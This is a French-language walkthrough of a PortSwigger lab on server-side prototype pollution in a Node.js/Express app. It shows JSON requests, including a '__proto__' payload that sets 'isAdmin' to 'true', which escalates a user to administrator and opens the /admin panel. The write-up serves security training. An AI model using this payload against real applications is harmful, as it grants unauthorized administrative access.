---
icon: code-branch
---

# Escalade de privilèges par prototype pollution côté serveur

### Privilege escalation via server-side prototype pollution

{% embed url="https://portswigger.net/web-security/prototype-pollution/server-side/lab-privilege-escalation-via-server-side-prototype-pollution" %}

#### Contexte du lab

L’application (Node.js + Express) **fusionne (“merge”) un objet JSON contrôlé par l’utilisateur** dans un objet JavaScript côté serveur, **sans filtrer** des clés dangereuses comme `__proto__`.\
Résultat : on peut **polluer `Object.prototype`** et injecter des propriétés qui seront héritées par d’autres objets.

Dans ce lab, c’est facile à repérer car **les propriétés héritées via la chaîne de prototype réapparaissent dans la réponse HTTP**.

<figure><img src="../../.gitbook/assets/image (110).png" alt=""><figcaption></figcaption></figure>

### 1) Point d’entrée (source) : requête JSON de mise à jour d’adresse

**Analyse de la requête**

Lors de la mise à jour de l’adresse utilisateur, l’application envoie en arrière-plan la requête JSON suivante :

{% code overflow="wrap" %}
```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "WTgq2JXh1WaH4oRdDbqX28gKv8stV3rE"
}
```
{% endcode %}

La réponse du serveur contient les informations utilisateur, y compris le champ sensible :

```json
{
  "username": "wiener",
  "firstname": "Peter",
  "lastname": "Wiener",
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "isAdmin": false
}
```

**Identification de la vulnérabilité**

En ajoutant une clé spéciale `__proto__` dans le corps JSON :

```json
"__proto__":  {
"foo":"bar"}
```

on observe que la réponse du serveur reflète la propriété `foo`.

```json
"foo":"bar"
}
```

Cela confirme que :

* Le serveur **fusionne directement l’objet utilisateur**
* La **pollution du prototype global (`Object.prototype`) est possible**
* Les propriétés héritées sont visibles et exploitées

<figure><img src="../../.gitbook/assets/image (112).png" alt=""><figcaption></figcaption></figure>

**Exploitation : élévation de privilèges**

La propriété intéressante ici est `isAdmin`, utilisée par l’application pour déterminer les privilèges.

On injecte donc cette propriété dans le prototype global :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "WTgq2JXh1WaH4oRdDbqX28gKv8stV3rE",
  "__proto__": {
    "isAdmin": "true"
  }
}
```

**Résultat**

* La propriété `isAdmin` est désormais héritée depuis `Object.prototype`
* Lors des contrôles d’autorisation, l’application considère l’utilisateur comme **administrateur**

<figure><img src="../../.gitbook/assets/image (113).png" alt=""><figcaption></figcaption></figure>

* Accès au panneau `/admin`

<figure><img src="../../.gitbook/assets/image (114).png" alt=""><figcaption></figcaption></figure>
